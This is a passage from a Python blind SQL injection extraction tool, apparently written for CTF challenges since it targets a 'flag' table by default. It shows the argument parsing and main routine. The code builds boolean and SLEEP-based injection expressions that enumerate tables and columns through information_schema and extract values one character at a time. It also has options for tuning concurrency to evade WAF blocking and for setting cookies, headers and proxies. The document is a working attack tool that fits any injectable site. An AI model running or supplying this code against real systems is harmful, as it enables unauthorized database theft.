    p.add_argument("--true-payload", default=None, help="TRUE 分支模板，含 {q}")
    p.add_argument("--false-payload", default=None, help="FALSE 分支模板，含 {q}")
    p.add_argument("--probe-true", default=None,
                   help="恒真探针 payload（默认按 --preset 自动生成，用于探测页面真假特征）")
    p.add_argument("--probe-false", default=None, help="恒假探针 payload")
    p.add_argument("--expr", default=None, help="条件表达式，含 {i} 与 {c}")
    p.add_argument("--len-expr", default=None,
                   help="手动指定长度表达式，如 length((select flag from flag limit 1))")
    p.add_argument("--skip-length", action="store_true",
                   help="跳过自动长度探测，一直抽到 NULL 为止")
    p.add_argument("--list-tables", action="store_true", help="改为列出当前库所有表名")
    p.add_argument("--list-columns", metavar="TABLE", default=None,
                   help="改为列出指定表的所有列名")
    p.add_argument("--match", default=None,
                   help="TRUE 响应必须匹配的正则（判定最稳的方式，强烈建议会用就用）")
    p.add_argument("--probe", action="store_true", help="只做指纹自检，不抽取数据")

    g = p.add_argument_group("数据目标（默认读 flag 表的 flag 列）")
    g.add_argument("--table", default="flag")
    g.add_argument("--column", default="flag")
    g.add_argument("--where", default="", help='附加 WHERE，如 "id=1"')

    s = p.add_argument_group("稳定性 / 速度")
    s.add_argument("--threads", type=int, default=4, help="并发线程数（默认 4，太高易被 WAF 拦）")
    s.add_argument("--delay", type=float, default=0.0, help="每次请求间隔秒（默认 0）")
    s.add_argument("--retries", type=int, default=4, help="网络失败重试次数（默认 4）")
    s.add_argument("--retry-backoff", type=float, default=0.4, help="重试退避基数（指数增长）")
    s.add_argument("--timeout", type=float, default=10.0, help="单请求超时秒（默认 10）")
    s.add_argument("--max-time", type=float, default=0, help="全局超时秒（0 = 不限）")
    s.add_argument("--max-len", type=int, default=512, help="长度上界（默认 512）")
    s.add_argument("--max-chars", type=int, default=64,
                   help="最多抽取字符数（默认 64；列 information_schema 时会自动放大）")
    s.add_argument("--no-confirm", action="store_true", help="跳过启动指纹自检")
    s.add_argument("--no-auto-ascii", action="store_true",
                   help="不自动识别取码函数（ascii/unicode），照 --expr 原样用")
    s.add_argument("--no-redirect", action="store_true", help="不跟随 302")
    s.add_argument("--ignore-env-proxy", action="store_true", help="忽略系统代理环境变量")
    s.add_argument("--proxy", default=None, help="代理，如 http://127.0.0.1:8080")
    s.add_argument("--slow", type=float, default=3.0, help="慢请求统计阈值秒（默认 3）")
    s.add_argument("--time-blind", action="store_true",
                   help="强制使用时间盲注判定（页面完全一样、只有快慢时用）")
    s.add_argument("--time-threshold", type=float, default=1.0,
                   help="时间盲注判定阈值秒：耗时 >= 这个值判为真（默认 1.0）")
    s.add_argument("--time-probe", default=None,
                   help="延时子句模板（默认 MySQL：CASE WHEN 1=1 THEN SLEEP({s}) ELSE 0 END）")
    s.add_argument("--quiet", action="store_true", help="减少进度输出")

    s2 = p.add_argument_group("请求定制")
    s2.add_argument("-H", "--header", action="append", default=[], help="额外请求头 'K: V'")
    s2.add_argument("-b", "--cookie", action="append", default=[], help="额外 Cookie 'k=v'")

    a = p.parse_args(argv)

    if a.true_payload is None or a.false_payload is None:
        t, f = PRESETS[a.preset]
        a.true_payload = a.true_payload or t
        a.false_payload = a.false_payload or f

    pt, pf = PROBE_HINTS[a.preset]
    a.probe_true = a.probe_true or pt
    a.probe_false = a.probe_false or pf

    # ---- 时间盲注相关准备 ----
    if not a.time_probe:
        a.time_probe = "SLEEP({s})"          # 只写延时片段，条件由脚本用 IF(...) 包
    if "{s}" not in a.time_probe:
        a.time_probe = a.time_probe + " SLEEP({s})"
    if a.time_threshold < 0.3:
        a.time_threshold = 0.3               # 太小的阈值会被网络抖动骗到
    a.sleep_seconds = round(a.time_threshold * 2, 2)

    if a.list_tables:
        a.expr = ("ascii(substr((select group_concat(table_name) from "
                  "information_schema.tables where table_schema=database()),{i},1))>{c}")
        a.max_chars = max(a.max_chars, 256)
    elif a.list_columns:
        a.expr = ("ascii(substr((select group_concat(column_name) from "
                  "information_schema.columns where table_name='%s'),{i},1))>{c}"
                  % a.list_columns.replace("'", "''"))
        a.max_chars = max(a.max_chars, 256)
    elif a.expr is None:
        where = a.where.strip() or "1=1"
        a.expr = ("ascii(substr((select group_concat(%s) from %s where %s),{i},1))>{c}"
                  % (a.column, a.table, where))

    if "{c}" not in a.expr:
        p.error("--expr 必须包含 {c}（比较阈值）")
    if "{i}" not in a.expr:
        p.error("--expr 必须包含 {i}（字符位置）")

    headers, cookies = {}, {}
    for item in a.header:
        if ":" in item:
            k, v = item.split(":", 1)
            headers[k.strip()] = v.strip()
    for item in a.cookie:
        if "=" in item:
            k, v = item.split("=", 1)
            cookies[k.strip()] = v.strip()
    headers.setdefault("User-Agent",
                       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) bool_blind/1.1")
    a.headers, a.cookies = headers, cookies
    a.post_data = dict(kv.split("=", 1) for kv in a.post_data.split("&") if "=" in kv)
    return a


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
def main(argv=None):
    setup_console()
    a = parse_args(argv)
    stop = Stopwatch(a.max_time)
    engine = RequestEngine(a)

    log("[*] 目标      : %s %s" % (a.method, a.url))
    log("[*] TRUE 模板 : %s" % a.true_payload)
    log("[*] FALSE模板 : %s" % a.false_payload)
    log("[*] 条件表达式: %s" % a.expr)
    if _SPLICE_WARN:
        log("[!] %s" % _SPLICE_WARN[0])

    try:
        oracle = Oracle(engine, a)
    except RuntimeError as e:
        log("[!] 初始化失败: %s" % e)
        return 1
    log("[*] 判定方式  : %s" % oracle.describe())

    # ---- 自动识别用的取码函数：MySQL=ascii，SQLite=unicode ----
    # （SQLite 没有 ascii()，用它会直接报错，所有位置都"取不到"）
    if not a.no_auto_ascii:
        try:
            func, why = pick_ascii_func(engine, a, oracle)
            if func and func != "ascii":
                a.ascii_func = func
                a.expr = a.expr.replace("ascii(substr", "%s(substr" % func)
                if a.len_expr:
                    a.len_expr = a.len_expr
                log("[i] 该目标不支持 ascii()，已自动改用 %s()" % func)
        except Exception as e:  # noqa: BLE001
            log("[i] 取码函数自动识别跳过：%s" % e)

    if not a.no_confirm:
        bad = oracle.self_check()
        if bad:
            log("[!] 自检不稳定（%d 次异常）。排查顺序："
                "① 注入点/payload 模板是否正确 ② 换 --preset "
                "③ 用 --match '<TRUE 响应独有字符串>' 指定判定" % bad)
        else:
            log("[+] 自检通过：恒真/恒假探针判定正确，可以开始抽取")

    if a.probe:
        log("[*] --probe 结束，本次共 %d 个请求" % engine.count)
        return 0

    ex = Extractor(a, engine, oracle)
    try:
        text = ex.run(stop)
    except KeyboardInterrupt:
        log("\n[!] 已手动中断")
        return 130
    except RuntimeError as e:
        log("[!] 抽取中止: %s" % e)
        return 1

    log("")
    log("=" * 64)
    log("[+] 原始结果: %r" % text)
    m = FLAG_RE.search(text)
    if m:
        log("[+] 提取到 FLAG: %s" % m.group(0))
    log("[*] 统计: 请求 %d | 错误 %d | 重试 %d | 慢请求 %d | 耗时 %.1fs | 平均 %.1f req/s"
        % (engine.count, engine.errors, engine.retries_used, engine.slow,
           stop.elapsed, engine.count / stop.elapsed if stop.elapsed else 0))
    log("=" * 64)
    return 0


if __name__ == "__main__":
    sys.exit(main())